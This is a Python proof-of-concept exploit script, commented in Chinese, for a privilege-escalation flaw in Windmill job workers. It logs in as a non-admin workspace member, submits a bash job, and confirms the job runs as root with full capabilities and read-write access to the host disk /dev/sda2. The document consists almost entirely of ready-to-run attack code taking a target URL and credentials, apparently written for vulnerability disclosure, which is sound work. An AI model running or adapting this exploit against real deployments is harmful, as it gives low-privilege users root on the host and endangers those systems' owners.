#!/usr/bin/env python3
"""Windmill 任务 Worker 默认 privileged 运行 PoC

普通 workspace 成员（developer，非超管）创建并运行一个 bash 脚本，任务以
uid=0 执行并继承容器全部 capability，可读写宿主机块设备。

用法：
    python exp.py https://TARGET [workspace] [email] [password]
"""
import json
import sys
import time
import urllib.error
import urllib.request

TARGET = (sys.argv[1] if len(sys.argv) > 1 else "https://TARGET").rstrip("/")
WORKSPACE = sys.argv[2] if len(sys.argv) > 2 else "victim"
EMAIL = sys.argv[3] if len(sys.argv) > 3 else "tenant3@example.com"
PASSWORD = sys.argv[4] if len(sys.argv) > 4 else "tenant3pass"
DEVICE = "/dev/sda2"

PAYLOAD = (
    "id\n"
    "grep CapEff /proc/self/status\n"
    "ls -l /dev/sd* 2>&1\n"
    "python3 -c \"import os; fd=os.open('/dev/sda2', os.O_RDWR); "
    "d=os.pread(fd,2048,0); print('host_disk_fd=',fd); "
    "print('ext4_magic=', d[1080:1082].hex()); os.close(fd)\"\n"
)


def req(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(TARGET + path, data=data, method=method)
    if body is not None:
        r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def main():
    print("[*] target:", TARGET)

    st, body = req("POST", "/api/auth/login",
                   body={"email": EMAIL, "password": PASSWORD})
    if st != 200:
        print(f"[-] login failed: {st} {body}")
        return 1
    token = body.strip().strip('"')
    print(f"[+] logged in as ordinary member: {EMAIL}")

    st, body = req("GET", "/api/users/whoami", token)
    who = json.loads(body) if st == 200 else {}
    print(f"[+] whoami: super_admin={who.get('super_admin')} username={who.get('username')}")
    if who.get("super_admin") is not False:
        print("[-] account is super_admin, evidence would not prove low-privilege access")
        return 1

    path = f"u/{who.get('username') or 'tenant3'}/poc_{int(time.time())}"
    st, body = req("POST", f"/api/w/{WORKSPACE}/scripts/create", token,
                   {"path": path, "content": PAYLOAD, "language": "bash",
                    "summary": "worker privilege poc", "description": ""})
    if st not in (200, 201):
        print(f"[-] create script failed: {st} {body}")
        return 1
    print(f"[+] created script: {path}")

    st, body = req("POST", f"/api/w/{WORKSPACE}/jobs/run/p/{path}", token, {"args": {}})
    if st not in (200, 201):
        print(f"[-] run failed: {st} {body}")
        return 1
    job = body.strip().strip('"')
    print(f"[+] submitted job: {job}")

    for _ in range(60):
        st, body = req("GET", f"/api/w/{WORKSPACE}/jobs_u/get/{job}", token)
        if st == 200 and json.loads(body).get("type") == "CompletedJob":
            break
        time.sleep(1)
    else:
        print("[-] job timed out")
        return 1

    st, logs = req("GET", f"/api/w/{WORKSPACE}/jobs_u/get_logs/{job}", token)
    start = logs.find("--- BASH CODE EXECUTION ---")
    if start >= 0:
        logs = logs[start:]
    print("\n===== job logs =====")
    print(logs.strip())
    print("====================")

    checks = {
        "root_uid": "uid=0(root)" in logs,
        "all_caps": "000001ffffffffff" in logs,
        "host_device": DEVICE in logs,
        "host_fs_read": "ext4_magic= 53ef" in logs,
    }
    for name, ok in checks.items():
        print(f"[{'ok' if ok else '!!'}] {name}={ok}")

    st, _ = req("POST", f"/api/w/{WORKSPACE}/scripts/delete/p/{path}", token)
    if st in (200, 204):
        print(f"[cleanup] script {path} deleted")
    else:
        print(f"[cleanup] script {path} kept (HTTP {st}: developer cannot delete, admin cleanup needed)")

    if all(checks.values()):
        print("RESULT: VULNERABLE ordinary member -> root + all capabilities + host root disk R/W")
        return 0
    print("RESULT: NOT CONFIRMED")
    return 1


if __name__ == "__main__":
    sys.exit(main())
